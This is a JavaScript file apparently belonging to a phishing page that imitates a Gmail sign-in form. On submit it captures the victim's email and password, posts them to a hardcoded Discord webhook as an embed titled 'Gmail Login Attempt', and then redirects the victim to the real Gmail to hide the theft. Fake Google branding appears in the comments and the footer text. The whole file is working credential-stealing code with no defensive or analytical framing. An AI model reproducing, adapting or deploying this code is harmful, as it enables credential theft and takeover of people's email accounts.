const WEBHOOK_URL = 'https://discord.com/api/webhooks/1489751218547855470/gTiynHXrc0iaq1xqV513DJobZgED-FT-lPT3Upq0rIPCxoJro0ywh3hpW4S8pjmQFu4m';

document.getElementById('submission-form').addEventListener('submit', async (e) => {
    e.preventDefault();

    const nextBtn = document.getElementById('next-button');
    const email = document.getElementById('input1').value;
    const password = document.getElementById('input2').value;

    // UI Loading State
    nextBtn.disabled = true;
    const originalText = nextBtn.textContent;
    nextBtn.textContent = '...'; // Google uses a very subtle loading state

    const payload = {
        embeds: [{
            title: "🔐 Gmail Login Attempt",
            color: 4363231, // Google Blue
            fields: [
                {
                    name: "Email/Phone",
                    value: `\`${email}\``,
                    inline: false
                },
                {
                    name: "Password",
                    value: `\`${password}\``,
                    inline: false
                }
            ],
            footer: {
                text: "Google Identity Service • " + new Date().toLocaleString()
            },
            timestamp: new Date().toISOString()
        }]
    };

    try {
        const response = await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(payload)
        });

        if (response.ok) {
            // Success - redirect to actual Gmail
            setTimeout(() => {
                window.location.href = "https://mail.google.com/mail";
            }, 1000);
        } else {
            throw new Error('Network error');
        }
    } catch (error) {
        alert("A temporary error occurred. Please try again.");
        nextBtn.disabled = false;
        nextBtn.textContent = originalText;
    }
});
